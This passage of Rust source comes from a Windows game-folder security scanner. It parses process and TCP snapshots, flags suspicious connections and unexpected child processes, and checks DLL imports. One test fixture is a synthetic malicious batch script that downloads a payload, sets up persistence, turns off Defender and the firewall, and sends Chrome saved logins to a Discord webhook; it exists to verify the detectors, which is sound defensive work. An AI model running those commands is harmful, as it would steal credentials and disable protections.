            matches!(c, '.' | ',' | ';' | ':' | ')' | ']' | '}' | '\\' | '\'')
        });
        if u.len() > 8 && u.len() < 2048 {
            set.insert(u.to_string());
        }
        if set.len() >= 300 {
            break;
        }
    }
    set.into_iter().collect()
}

pub fn is_valid_ipv4(s: &str) -> bool {
    let parts: Vec<&str> = s.split('.').collect();
    if parts.len() != 4 {
        return false;
    }
    parts.iter().all(|p| {
        !p.is_empty() && p.len() <= 3 && p.parse::<u16>().map(|n| n <= 255).unwrap_or(false)
    })
}

pub fn extract_ips(text: &str) -> Vec<String> {
    let mut set = BTreeSet::new();
    for m in RE_IP.find_iter(text) {
        let ip = m.as_str();
        if !is_valid_ipv4(ip) {
            continue;
        }
        if ip == "0.0.0.0"
            || ip == "255.255.255.255"
            || ip.starts_with("127.")
            || ip.starts_with("0.")
        {
            continue;
        }
        set.insert(ip.to_string());
        if set.len() >= 300 {
            break;
        }
    }
    set.into_iter().collect()
}

pub fn first_raw_ip_url(text: &str) -> Option<String> {
    RE_RAW_IP_URL.find(text).map(|m| m.as_str().to_string())
}

// ------------------------- Monitoramento de rede -------------------------

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NetworkEvent {
    pub pid: u32,
    pub process: String,
    pub remote_ip: String,
    pub remote_port: u16,
    pub protocol: String,
    pub state: String,
    #[serde(default)]
    pub hostname: Option<String>,
    pub first_seen: String,
    pub last_seen: String,
    pub suspicious: bool,
    #[serde(default)]
    pub reasons: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NetworkReport {
    pub target_path: String,
    pub mode: String,
    pub started_at: String,
    pub duration_secs: u64,
    pub events: Vec<NetworkEvent>,
    pub suspicious_count: usize,
    #[serde(default)]
    pub notes: Vec<String>,
}

pub const COMMON_PORTS: &[u16] = &[80, 443, 3074, 3478, 3479, 3480, 4379, 4380];
const UNEXPECTED_CHILDREN: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "curl.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "wmic.exe",
    "schtasks.exe",
    "reg.exe",
    "net.exe",
    "net1.exe",
    "sc.exe",
    "msbuild.exe",
    "installutil.exe",
    "bash.exe",
    "wsl.exe",
];

pub fn is_common_port(port: u16) -> bool {
    COMMON_PORTS.contains(&port)
        || (27000..=27050).contains(&port)
        || (27031..=27036).contains(&port)
        || (50000..=50100).contains(&port)
}

fn ip_is_loopback_or_unspecified(ip: &str) -> bool {
    ip.is_empty()
        || ip == "0.0.0.0"
        || ip == "::"
        || ip == "::1"
        || ip.starts_with("127.")
        || ip.eq_ignore_ascii_case("localhost")
}

pub fn is_public_ip(ip: &str) -> bool {
    if ip_is_loopback_or_unspecified(ip) {
        return false;
    }
    match ip.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(v4)) => {
            let o = v4.octets();
            !(v4.is_private()
                || v4.is_loopback()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.is_broadcast()
                || (o[0] == 100 && (64..=127).contains(&o[1]))
                || v4.is_multicast())
        }
        Ok(std::net::IpAddr::V6(v6)) => {
            !(v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || (v6.segments()[0] & 0xfe00) == 0xfc00
                || (v6.segments()[0] & 0xffc0) == 0xfe80)
        }
        Err(_) => false,
    }
}

fn normalize_remote_ip(ip: &str) -> String {
    let s = ip.trim();
    let s = s.strip_prefix("::ffff:").unwrap_or(s);
    s.to_string()
}

fn norm_win_path(p: &Path) -> String {
    let mut s = p.to_string_lossy().replace('/', "\\");
    // `std::fs::canonicalize` no Windows devolve `\\?\C:\...` (e `\\?\UNC\...`); o CIM devolve `C:\...`.
    if let Some(rest) = s.strip_prefix(r"\\?\UNC\") {
        s = format!(r"\\{rest}");
    } else if let Some(rest) = s.strip_prefix(r"\\?\") {
        s = rest.to_string();
    }
    s.trim_end_matches('\\').to_lowercase()
}

fn path_is_under_root(path: &Path, root: &Path) -> bool {
    let root_s = norm_win_path(root);
    let path_s = norm_win_path(path);
    path_s == root_s || path_s.starts_with(&format!("{root_s}\\"))
}

fn as_array(v: &Value) -> Vec<Value> {
    match v {
        Value::Array(a) => a.clone(),
        Value::Null => vec![],
        other => vec![other.clone()],
    }
}

fn json_u32(v: &Value) -> Option<u32> {
    v.as_u64()
        .map(|x| x as u32)
        .or_else(|| v.as_str().and_then(|s| s.parse().ok()))
}

fn json_u16(v: &Value) -> Option<u16> {
    v.as_u64()
        .map(|x| x as u16)
        .or_else(|| v.as_str().and_then(|s| s.parse().ok()))
}

fn add_ptr_reason(e: &mut NetworkEvent, reverse: Option<&HashMap<String, String>>) {
    // A ausencia de PTR e apenas informativa (relays de jogos/Steam e muitos servidores
    // legitimimos nao tem DNS reverso): so preenche o hostname quando ha PTR, sem marcar suspeito.
    if let Some(map) = reverse {
        if is_public_ip(&e.remote_ip) {
            if let Some(h) = map
                .get(&e.remote_ip)
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
            {
                if e.hostname.is_none() {
                    e.hostname = Some(h.to_string());
                }
            }
        }
    }
    e.suspicious = !e.reasons.is_empty();
}

struct ProcInfo {
    pid: u32,
    #[allow(dead_code)]
    ppid: u32,
    name: String,
    exe: Option<PathBuf>,
}

/// Funcao pura: interpreta o JSON do snapshot (procs + conns) e monta eventos da arvore do jogo.
pub fn parse_network_snapshot(
    snapshot: &Value,
    game_root: &Path,
    reverse: Option<&HashMap<String, String>>,
) -> Vec<NetworkEvent> {
    let mut procs: HashMap<u32, ProcInfo> = HashMap::new();
    let mut children: HashMap<u32, Vec<u32>> = HashMap::new();
    for p in as_array(&snapshot["procs"]) {
        let Some(pid) = json_u32(&p["ProcessId"]) else {
            continue;
        };
        let ppid = json_u32(&p["ParentProcessId"]).unwrap_or(0);
        let name = p["Name"].as_str().unwrap_or("").to_string();
        let exe = p["ExecutablePath"]
            .as_str()
            .filter(|s| !s.trim().is_empty())
            .map(PathBuf::from);
        children.entry(ppid).or_default().push(pid);
        procs.insert(
            pid,
            ProcInfo {
                pid,
                ppid,
                name,
                exe,
            },
        );
    }
    let mut roots: Vec<u32> = procs
        .values()
        .filter(|p| {
            p.exe
                .as_ref()
                .map(|e| path_is_under_root(e, game_root))
                .unwrap_or(false)
        })
        .map(|p| p.pid)
        .collect();
    roots.sort();
    let mut in_tree: HashMap<u32, bool> = HashMap::new(); // pid -> is_descendant
    let mut queue: VecDeque<(u32, bool)> = VecDeque::new();
    for r in roots {
        in_tree.insert(r, false);
        queue.push_back((r, false));
    }
    while let Some((pid, _is_desc)) = queue.pop_front() {
        if let Some(kids) = children.get(&pid) {
            for k in kids {
                if !in_tree.contains_key(k) {
                    in_tree.insert(*k, true);
                    queue.push_back((*k, true));
                }
            }
        }
    }
    let now = Local::now().to_rfc3339();
    let mut out = Vec::new();
    for c in as_array(&snapshot["conns"]) {
        let Some(owner) = json_u32(&c["OwningProcess"]) else {
            continue;
        };
        let Some(is_desc) = in_tree.get(&owner).copied() else {
            continue;
        };
        let remote_ip = normalize_remote_ip(c["RemoteAddress"].as_str().unwrap_or(""));
        let Some(remote_port) = json_u16(&c["RemotePort"]) else {
            continue;
        };
        if remote_port == 0 || ip_is_loopback_or_unspecified(&remote_ip) {
            continue;
        }
        let state = c["State"].as_str().unwrap_or("").to_string();
        if state.eq_ignore_ascii_case("Listen") {
            continue;
        }
        let proc = procs.get(&owner);
        let name = proc
            .map(|p| p.name.clone())
            .unwrap_or_else(|| format!("PID {owner}"));
        let mut reasons = Vec::new();
        if !is_common_port(remote_port) {
            reasons.push(format!(
                "porta remota {remote_port} fora da lista comum de jogos/Steam/HTTP(S)"
            ));
        }
        if is_desc && UNEXPECTED_CHILDREN.contains(&name.to_lowercase().as_str()) {
            reasons.push(format!(
                "processo filho inesperado '{}' com conexão de rede",
                name
            ));
        }
        let mut e = NetworkEvent {
            pid: owner,
            process: name,
            remote_ip,
            remote_port,
            protocol: "TCP".into(),
            state,
            hostname: None,
            first_seen: now.clone(),
            last_seen: now.clone(),
            suspicious: !reasons.is_empty(),
            reasons,
        };
        add_ptr_reason(&mut e, reverse);
        out.push(e);
    }
    out
}

/// Coleta um snapshot de processos + conexoes TCP via PowerShell (somente leitura).
pub fn network_snapshot() -> Result<Value, String> {
    let script = r#"
$procs = @(Get-CimInstance Win32_Process -ErrorAction SilentlyContinue | ForEach-Object {
  [pscustomobject]@{ ProcessId = [int]$_.ProcessId; ParentProcessId = [int]$_.ParentProcessId; Name = [string]$_.Name; ExecutablePath = [string]$_.ExecutablePath }
})
$conns = @(Get-NetTCPConnection -ErrorAction SilentlyContinue | Where-Object { $_.RemotePort -gt 0 -and $_.RemoteAddress -and $_.RemoteAddress -ne '0.0.0.0' -and $_.RemoteAddress -ne '::' } | ForEach-Object {
  [pscustomobject]@{ OwningProcess = [int]$_.OwningProcess; RemoteAddress = [string]$_.RemoteAddress; RemotePort = [int]$_.RemotePort; State = [string]$_.State }
})
[pscustomobject]@{ procs = $procs; conns = $conns }
"#;
    proc::run_ps_json(script, None, 45)
}

/// DNS reverso em lote via .NET (best-effort, timeout curto). IPs sem PTR ficam fora do mapa.
pub fn reverse_dns_batch(ips: &[String]) -> HashMap<String, String> {
    let mut out = HashMap::new();
    let unique: Vec<String> = ips
        .iter()
        .filter(|ip| is_public_ip(ip))
        .cloned()
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(60)
        .collect();
    if unique.is_empty() {
        return out;
    }
    let script = r#"
$out = @()
foreach ($ip in @($ips)) {
  try {
    $h = [System.Net.Dns]::GetHostEntry($ip).HostName
    if ($h) { $out += [pscustomobject]@{ ip = $ip; host = [string]$h } }
  } catch {}
}
$out
"#;
    if let Ok(v) = proc::run_ps_json(script, Some(&json!({ "ips": unique })), 30) {
        for item in as_array(&v) {
            if let (Some(ip), Some(host)) = (item["ip"].as_str(), item["host"].as_str()) {
                if !host.trim().is_empty() {
                    out.insert(ip.to_string(), host.to_string());
                }
            }
        }
    }
    out
}

#[derive(Debug, Clone)]
pub enum NetworkMode {
    Attach,
    Launch(PathBuf),
}

fn mode_label(mode: &NetworkMode) -> String {
    match mode {
        NetworkMode::Attach => "anexar ao jogo aberto".into(),
        NetworkMode::Launch(exe) => format!("iniciar {} e monitorar", exe.display()),
    }
}

/// Monitora a rede do jogo por `seconds` (consentimento obrigatorio na UI).
pub fn monitor_network(
    game_dir: &Path,
    mode: &NetworkMode,
    seconds: u64,
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(&str),
) -> Result<NetworkReport, String> {
    if !game_dir.is_dir() {
        return Err(format!(
            "pasta do jogo nao encontrada: {}",
            game_dir.display()
        ));
    }
    let game_dir = game_dir
        .canonicalize()
        .unwrap_or_else(|_| game_dir.to_path_buf());
    let started = Local::now().to_rfc3339();
    let mut notes: Vec<String> = Vec::new();
    if let NetworkMode::Launch(exe) = mode {
        if !exe.exists() {
            return Err(format!("executavel nao encontrado: {}", exe.display()));
        }
        let exe_canon = exe.canonicalize().unwrap_or_else(|_| exe.clone());
        if !path_is_under_root(&exe_canon, &game_dir) {
            return Err(
                "por seguranca, o executavel a iniciar precisa estar dentro da pasta do jogo"
                    .into(),
            );
        }
        // SEGURANÇA: o PC Sentinel roda elevado. Iniciar o executável do jogo diretamente herdaria
        // o token de administrador (um jogo/ativador malicioso viraria admin). Abrimos pelo
        // explorer.exe (shell do usuário), que inicia o jogo com integridade média.
        let sysroot = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let explorer = PathBuf::from(&sysroot).join("explorer.exe");
        let launcher = if explorer.is_file() {
            explorer.to_string_lossy().into_owned()
        } else {
            "explorer.exe".to_string()
        };
        let child = std::process::Command::new(&launcher)
            .arg(&exe_canon)
            .current_dir(exe_canon.parent().unwrap_or(&game_dir))
            .spawn()
            .map_err(|e| format!("falha ao abrir o jogo pelo shell do usuário: {e}"))?;
        notes.push(format!(
            "Jogo iniciado pelo shell do usuário (sem privilégios de administrador; PID do explorer {}); ele NÃO é encerrado ao fim do monitoramento.",
            child.id()
        ));
    }
    let seconds = seconds.clamp(4, 3600);
    let polls = (seconds + 1) / 2;
    let mut events: BTreeMap<(u32, String, u16), NetworkEvent> = BTreeMap::new();
    let mut warned_no_proc = false;
    for i in 0..polls {
        if task.map(|t| t.cancelled()).unwrap_or(false) {
            notes.push("Monitoramento cancelado pelo usuário.".into());
            break;
        }
        progress(&format!(
            "Rede: amostra {}/{} ({} s)",
            i + 1,
            polls,
            seconds
        ));
        match network_snapshot() {
            Ok(snap) => {
                let sample = parse_network_snapshot(&snap, &game_dir, None);
                if sample.is_empty() && !warned_no_proc {
                    let procs = as_array(&snap["procs"]);
                    let has_game = procs.iter().any(|p| {
                        p["ExecutablePath"]
                            .as_str()
                            .map(|e| path_is_under_root(Path::new(e), &game_dir))
                            .unwrap_or(false)
                    });
                    if !has_game {
                        notes.push(
                            "Nenhum processo do jogo foi encontrado em execução nesta amostra."
                                .into(),
                        );
                        warned_no_proc = true;
                    }
                }
                for e in sample {
                    let key = (e.pid, e.remote_ip.clone(), e.remote_port);
                    match events.get_mut(&key) {
                        Some(prev) => {
                            prev.last_seen = e.last_seen.clone();
                            prev.state = e.state.clone();
                        }
                        None => {
                            events.insert(key, e);
                        }
                    }
                }
            }
            Err(e) => notes.push(format!("Falha ao coletar snapshot de rede: {e}")),
        }
        if i + 1 < polls {
            // espera 2 s em fatias para respeitar cancelamento
            for _ in 0..20 {
                if task.map(|t| t.cancelled()).unwrap_or(false) {
                    break;
                }
                std::thread::sleep(Duration::from_millis(100));
            }
        }
    }
    // DNS reverso dos IPs publicos observados
    let observed_ips: Vec<String> = events.values().map(|e| e.remote_ip.clone()).collect();
    let reverse = reverse_dns_batch(&observed_ips);
    let mut final_events: Vec<NetworkEvent> = events.into_values().collect();
    for e in &mut final_events {
        add_ptr_reason(e, Some(&reverse));
    }
    final_events.sort_by(|a, b| {
        b.suspicious
            .cmp(&a.suspicious)
            .then_with(|| a.process.cmp(&b.process))
            .then_with(|| a.remote_ip.cmp(&b.remote_ip))
    });
    let suspicious_count = final_events.iter().filter(|e| e.suspicious).count();
    progress("Monitoramento de rede concluído");
    Ok(NetworkReport {
        target_path: game_dir.to_string_lossy().into_owned(),
        mode: mode_label(mode),
        started_at: started,
        duration_secs: seconds,
        events: final_events,
        suspicious_count,
        notes,
    })
}

/// Converte eventos suspeitos de rede em achados para o relatorio/veredito.
pub fn network_findings(report: &NetworkReport) -> Vec<Finding> {
    let mut out = Vec::new();
    for e in report.events.iter().filter(|e| e.suspicious) {
        let child = e
            .reasons
            .iter()
            .any(|r| r.contains("processo filho inesperado"));
        let sev = if child {
            Severity::High
        } else {
            Severity::Medium
        };
        out.push(Finding::new(
            "rede",
            sev,
            if child {
                "net_unexpected_child"
            } else {
                "net_suspicious"
            },
            if child {
                "Processo filho inesperado com conexão de rede"
            } else {
                "Conexão de rede suspeita durante a execução"
            },
            format!(
                "{} (PID {}) conectou em {}:{} ({}) — {}.{}",
                e.process,
                e.pid,
                e.remote_ip,
                e.remote_port,
                e.state,
                e.reasons.join("; "),
                e.hostname
                    .clone()
                    .map(|h| format!(" Host: {h}."))
                    .unwrap_or_default()
            ),
            Some(&PathBuf::from(&report.target_path)),
        ));
    }
    out
}

/// Interpreta o modo de monitoramento de rede:
/// `"attach"` (padrao) anexa a processos em execucao; `"launch:<caminho do exe>"` inicia o jogo.
pub fn parse_mode(s: &str) -> NetworkMode {
    let s = s.trim();
    if let Some(p) = s
        .strip_prefix("launch:")
        .or_else(|| s.strip_prefix("launch="))
    {
        let p = p.trim();
        if !p.is_empty() {
            return NetworkMode::Launch(PathBuf::from(p));
        }
    }
    NetworkMode::Attach
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(tag: &str) -> PathBuf {
        let p = std::env::temp_dir().join(format!("pcs-deps-{}-{tag}", std::process::id()));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    /// Monta um PE32+ sintetico com tabela de imports em uma secao .idata.
    pub fn synthetic_pe64(dlls: &[&str]) -> Vec<u8> {
        let mut b = vec![0u8; 2048];
        b[0] = b'M';
        b[1] = b'Z';
        b[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        let pe = 0x40usize;
        b[pe..pe + 4].copy_from_slice(b"PE\0\0");
        // COFF
        b[pe + 4..pe + 6].copy_from_slice(&0x8664u16.to_le_bytes());
        b[pe + 6..pe + 8].copy_from_slice(&1u16.to_le_bytes()); // 1 secao
        b[pe + 20..pe + 22].copy_from_slice(&0xF0u16.to_le_bytes()); // SizeOfOptionalHeader
        let opt = pe + 24;
        b[opt..opt + 2].copy_from_slice(&0x20bu16.to_le_bytes());
        b[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes());
        let dd = opt + 112;
        // Import directory RVA 0x1000, size 64
        b[dd + 8..dd + 12].copy_from_slice(&0x1000u32.to_le_bytes());
        b[dd + 12..dd + 16].copy_from_slice(&64u32.to_le_bytes());
        // secao
        let sec = opt + 0xF0;
        b[sec..sec + 6].copy_from_slice(b".idata");
        b[sec + 8..sec + 12].copy_from_slice(&0x400u32.to_le_bytes()); // VirtualSize
        b[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        b[sec + 16..sec + 20].copy_from_slice(&0x400u32.to_le_bytes()); // SizeOfRawData
        b[sec + 20..sec + 24].copy_from_slice(&0x200u32.to_le_bytes()); // PointerToRawData
                                                                        // import descriptors em file offset 0x200 (RVA 0x1000)
        let desc_base = 0x200usize;
        let name_base_rva = 0x1080u32;
        let name_base_off = 0x280usize;
        let mut name_off = name_base_off;
        for (i, dll) in dlls.iter().enumerate() {
            let d = desc_base + i * 20;
            let name_rva = name_base_rva + (name_off - name_base_off) as u32;
            b[d + 12..d + 16].copy_from_slice(&name_rva.to_le_bytes());
            b[name_off..name_off + dll.len()].copy_from_slice(dll.as_bytes());
            b[name_off + dll.len()] = 0;
            name_off += dll.len() + 1;
        }
        // descritor nulo ja e zero
        b
    }

    #[test]
    fn pe_parser_reads_imports_and_handles_garbage() {
        let pe = synthetic_pe64(&["KERNEL32.dll", "meucustom.dll", "user32.dll"]);
        let info = parse_pe_imports(&pe).unwrap();
        assert!(info.is_64);
        assert_eq!(info.machine, 0x8664);
        assert_eq!(
            info.imports,
            vec!["KERNEL32.dll", "meucustom.dll", "user32.dll"]
        );
        assert!(parse_pe_imports(b"nao e pe").is_err());
        assert!(parse_pe_imports(b"MZ").is_err());
        let mut trunc = pe.clone();
        trunc.truncate(0x50);
        assert!(parse_pe_imports(&trunc).is_err());
        // PE sem imports
        let mut noimp = synthetic_pe64(&[]);
        noimp[0x40 + 24 + 112 + 8..0x40 + 24 + 112 + 16].fill(0);
        let i2 = parse_pe_imports(&noimp).unwrap();
        assert!(i2.imports.is_empty());
    }

    #[test]
    fn dll_classification_system_local_absent() {
        assert!(is_system_dll("KERNEL32.dll"));
        assert!(is_system_dll("api-ms-win-crt-runtime-l1-1-0.dll"));
        assert!(is_system_dll("XInput1_4.dll"));
        assert!(is_system_dll("vcruntime140_1.dll"));
        assert!(!is_system_dll("steam_api64.dll"));
        assert!(!is_system_dll("meucustom.dll"));
        let imports = vec![
            DllImport {
                name: "KERNEL32.dll".into(),
                kind: "sistema".into(),
                found_path: None,
            },
            DllImport {
                name: "meucustom.dll".into(),
                kind: "ausente".into(),
                found_path: None,
            },
            DllImport {
                name: "d3d11.dll".into(),
                kind: "local".into(),
                found_path: Some(r"C:\Game\d3d11.dll".into()),
            },
        ];
        let f = dependency_findings_for("Game\\jogo.exe", Path::new(r"C:\Game\jogo.exe"), &imports);
        assert!(f
            .iter()
            .any(|x| x.rule == "dll_ausente" && x.severity == Severity::Medium));
        assert!(f
            .iter()
            .any(|x| x.rule == "dll_local_system_like" && x.severity == Severity::Low));
    }

    #[test]
    fn dependency_analysis_detects_missing_dll_and_scripts() {
        let root = tmp("deps");
        let game = root.join("MeuJogo");
        std::fs::create_dir_all(&game).unwrap();
        // jogo.exe importa KERNEL32 + dllsumida.dll
        std::fs::write(
            game.join("jogo.exe"),
            synthetic_pe64(&["KERNEL32.dll", "dllsumida.dll"]),
        )
        .unwrap();
        // script de ativacao realista (sintetico) com download + persistencia + evasao + exfil
        let bat = r#"@echo off
powershell -w hidden -EncodedCommand SQBFAFgA
powershell -c "Invoke-WebRequest http://203.0.113.7/payload.exe -OutFile %TEMP%\x.exe"
schtasks /create /tn Updater /tr %TEMP%\x.exe /sc onlogon
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v X /d %TEMP%\x.exe
Add-MpPreference -ExclusionPath C:\Games
netsh advfirewall set allprofiles state off
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" %TEMP%\ld
curl -F file=@%TEMP%\ld https://discord.com/api/webhooks/123/abc
"#;
        std::fs::write(game.join("Ativar.bat"), bat).unwrap();
        std::fs::write(game.join("leia-me.txt"), "isto e um jogo").unwrap();
        std::fs::write(
            game.join("instalador_setup.exe"),
            synthetic_pe64(&["KERNEL32.dll"]),
        )
        .unwrap();
        let report =
            analyze_dependencies(&game, Some(&HashMap::new()), None, &mut |_, _, _| {}).unwrap();
        assert!(report.scanned_pe >= 2);
        assert_eq!(
            report.imports_summary.absent >= 1,
            true,
            "resumo: {:?}",
            report.imports_summary
        );
        let rules: HashSet<&str> = report.findings.iter().map(|f| f.rule.as_str()).collect();
        for r in [
            "dll_ausente",
            "download_remote",
            "powershell_encoded",
            "shell_download",
            "persist_schtasks",
            "persist_runkey",
            "evasion_defender",
            "evasion_firewall",
            "exfil_browser",
            "exfil_webhook",
        ] {
            assert!(
                rules.contains(r),
                "faltou regra {r}; presentes: {:?}",
                rules
            );
        }
        assert!(report
            .indicators
            .urls
            .iter()
            .any(|u| u.contains("203.0.113.7")));
        assert!(report.indicators.ips.contains(&"203.0.113.7".to_string()));
        assert!(report.activators.iter().any(|a| a.contains("Ativar.bat")));
        assert!(report
            .installers
            .iter()
            .any(|i| i.contains("instalador_setup.exe")));
        // script benigno nao gera regra
        std::fs::write(game.join("limpo.bat"), "@echo off\necho Ola mundo\n").unwrap();
        let report2 =
            analyze_dependencies(&game, Some(&HashMap::new()), None, &mut |_, _, _| {}).unwrap();
        assert!(!report2
            .findings
            .iter()
            .any(|f| f.rule.starts_with("download")
                && f.path.clone().unwrap_or_default().contains("limpo.bat")));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn signed_installer_strings_remain_visible_but_do_not_raise_verdict_alone() {
        let root = tmp("signed-installer-context");
        let installer = root.join("dxwebsetup.exe");
        let mut bytes = synthetic_pe64(&["KERNEL32.dll"]);
        bytes.extend_from_slice(
            b"CurrentVersion\\Run rundll32.exe https://download.example/setup.cab",
        );
        std::fs::write(&installer, bytes).unwrap();

        let signed: HashMap<String, String> =
            [(installer.to_string_lossy().to_string(), "Valid".into())]
                .into_iter()
                .collect();
        let signed_report =
            analyze_dependencies(&root, Some(&signed), None, &mut |_, _, _| {}).unwrap();
        for rule in ["persist_runkey", "remote_exec_chain"] {
            let finding = signed_report
                .findings
                .iter()
                .find(|f| f.rule == rule)
                .unwrap();
            assert_eq!(finding.severity, Severity::Info);
            assert!(finding.detail.contains("validada pelo Windows"));
        }
        assert_eq!(
            scanners::compute_verdict(
                &signed_report.findings,
                true,
                false,
                false,
                false,
                0,
                0,
                0,
                0,
                0
            )
            .0,
            scanners::Verdict::Limpo
        );

        for status in [None, Some("HashMismatch")] {
            let unsigned: HashMap<String, String> = status
                .map(|value| {
                    [(installer.to_string_lossy().to_string(), value.to_string())]
                        .into_iter()
                        .collect()
                })
                .unwrap_or_default();
            let report =
                analyze_dependencies(&root, Some(&unsigned), None, &mut |_, _, _| {}).unwrap();
            for rule in ["persist_runkey", "remote_exec_chain"] {
                let finding = report.findings.iter().find(|f| f.rule == rule).unwrap();
                assert_eq!(finding.severity, Severity::High);
                assert!(!finding.detail.contains("validada pelo Windows"));
            }
            assert_eq!(
                scanners::compute_verdict(
                    &report.findings,
                    true,
                    false,
                    false,
                    false,
                    0,
                    0,
                    0,
                    0,
                    0
                )
                .0,
                scanners::Verdict::Suspeito
            );
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn behavior_rules_do_not_flag_benign_text() {
        let hits = detect_behavior_rules(
            "Este e um texto qualquer sobre jogos e futebol. Visite https://exemplo.com para mais.",
        );
        assert!(hits.is_empty(), "nao deveria gerar achados: {:?}", hits);
        assert_eq!(
            extract_urls("veja https://exemplo.com/a, e http://teste.org/x."),
            vec!["http://teste.org/x", "https://exemplo.com/a"]
        );
        assert_eq!(
            extract_ips("ip 8.8.8.8 e invalido 999.1.1.1 e local 127.0.0.1"),
            vec!["8.8.8.8"]
        );
        assert!(first_raw_ip_url("baixe http://45.33.32.156/x.bin agora").is_some());
    }

    #[test]
    fn signed_installer_context_does_not_hide_or_weaken_strong_rules() {
        for rule in ["persist_runkey", "remote_exec_chain"] {
            let (severity, contextual) =
                signed_installer_rule_severity(rule, Some("Valid"), Severity::High);
            assert_eq!(severity, Severity::Info);
            assert!(contextual);
            let (severity, contextual) =
                signed_installer_rule_severity(rule, Some("HashMismatch"), Severity::High);
            assert_eq!(severity, Severity::High);
            assert!(!contextual);
            let (severity, contextual) = signed_installer_rule_severity(rule, None, Severity::High);
            assert_eq!(severity, Severity::High);
            assert!(!contextual);
        }
        assert_eq!(
            signed_installer_rule_severity("powershell_encoded", Some("Valid"), Severity::High),
            (Severity::High, false)
        );
    }

    #[test]
    fn network_snapshot_parser_flags_ports_ptr_and_unexpected_child() {
        let root = tmp("net");
        let game_dir = root.join("Jogo");
        std::fs::create_dir_all(&game_dir).unwrap();
        let game_exe = game_dir.join("jogo.exe");
        std::fs::write(&game_exe, b"MZ").unwrap();
        let snap = json!({
            "procs": [
                {"ProcessId": 100, "ParentProcessId": 1, "Name": "jogo.exe", "ExecutablePath": game_exe.to_string_lossy()},
                {"ProcessId": 200, "ParentProcessId": 100, "Name": "powershell.exe", "ExecutablePath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
                {"ProcessId": 300, "ParentProcessId": 999, "Name": "outro.exe", "ExecutablePath": "C:\\Outro\\outro.exe"}
            ],
            "conns": [
                {"OwningProcess": 100, "RemoteAddress": "8.8.8.8", "RemotePort": 443, "State": "Established"},
                {"OwningProcess": 200, "RemoteAddress": "1.2.3.4", "RemotePort": 4444, "State": "Established"},
                {"OwningProcess": 100, "RemoteAddress": "127.0.0.1", "RemotePort": 27015, "State": "Established"},
                {"OwningProcess": 300, "RemoteAddress": "9.9.9.9", "RemotePort": 443, "State": "Established"},
                {"OwningProcess": 100, "RemoteAddress": "::ffff:8.8.4.4", "RemotePort": 80, "State": "Established"}
            ]
        });
        let rev: HashMap<String, String> = [
            ("8.8.8.8".to_string(), "dns.google".to_string()),
            ("8.8.4.4".to_string(), "dns2.google".to_string()),
        ]
        .into_iter()
        .collect();
        let evs = parse_network_snapshot(&snap, &game_dir, Some(&rev));
        // loopback e processo fora da arvore excluidos; 3 eventos do jogo
        assert_eq!(evs.len(), 3, "eventos: {evs:?}");
        let e100 = evs
            .iter()
            .find(|e| e.pid == 100 && e.remote_port == 443)
            .unwrap();
        assert!(
            !e100.suspicious,
            "porta comum + PTR nao deve ser suspeita: {:?}",
            e100.reasons
        );
        assert_eq!(e100.hostname.as_deref(), Some("dns.google"));
        let e200 = evs.iter().find(|e| e.pid == 200).unwrap();
        assert!(e200.suspicious);
        assert!(e200.reasons.iter().any(|r| r.contains("porta remota 4444")));
        assert!(e200
            .reasons
            .iter()
            .any(|r| r.contains("processo filho inesperado")));
        // ausencia de PTR nao e mais motivo de suspeita (relays legitimos nao tem DNS reverso)
        assert!(!e200.reasons.iter().any(|r| r.contains("PTR")));
        let e84 = evs.iter().find(|e| e.remote_ip == "8.8.4.4").unwrap();
        assert_eq!(e84.remote_port, 80);
        assert!(!e84.suspicious);
        // rede encontrada vira achado de severidade alta quando ha filho inesperado
        let rep = NetworkReport {
            target_path: game_dir.to_string_lossy().into_owned(),
            mode: "anexar".into(),
            started_at: "agora".into(),
            duration_secs: 10,
            suspicious_count: 1,
            events: vec![e200.clone()],
            notes: vec![],
        };
        let nf = network_findings(&rep);
        assert_eq!(nf.len(), 1);
        assert_eq!(nf[0].severity, Severity::High);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn public_ip_and_common_port_helpers() {
        assert!(is_public_ip("8.8.8.8"));
        assert!(!is_public_ip("192.168.0.1"));
        assert!(!is_public_ip("10.1.2.3"));
        assert!(!is_public_ip("172.16.5.4"));
        assert!(!is_public_ip("127.0.0.1"));
        assert!(!is_public_ip("169.254.1.2"));
        assert!(!is_public_ip("100.64.0.1"));
        assert!(!is_public_ip("::1"));
        assert!(is_common_port(443));
        assert!(is_common_port(27015));
        assert!(is_common_port(27036));
        assert!(is_common_port(50050));
        assert!(!is_common_port(4444));
        assert!(!is_common_port(23));
    }

    #[test]
    fn parse_mode_handles_attach_and_launch() {
        assert!(matches!(parse_mode("attach"), NetworkMode::Attach));
        assert!(matches!(parse_mode(""), NetworkMode::Attach));
        assert!(matches!(parse_mode("outro"), NetworkMode::Attach));
        match parse_mode("launch:C:\\Jogos\\jogo.exe") {
            NetworkMode::Launch(p) => assert_eq!(p, PathBuf::from(r"C:\Jogos\jogo.exe")),
            other => panic!("esperava Launch, veio {other:?}"),
        }
        match parse_mode(" launch= D:\\Game\\a b.exe ") {
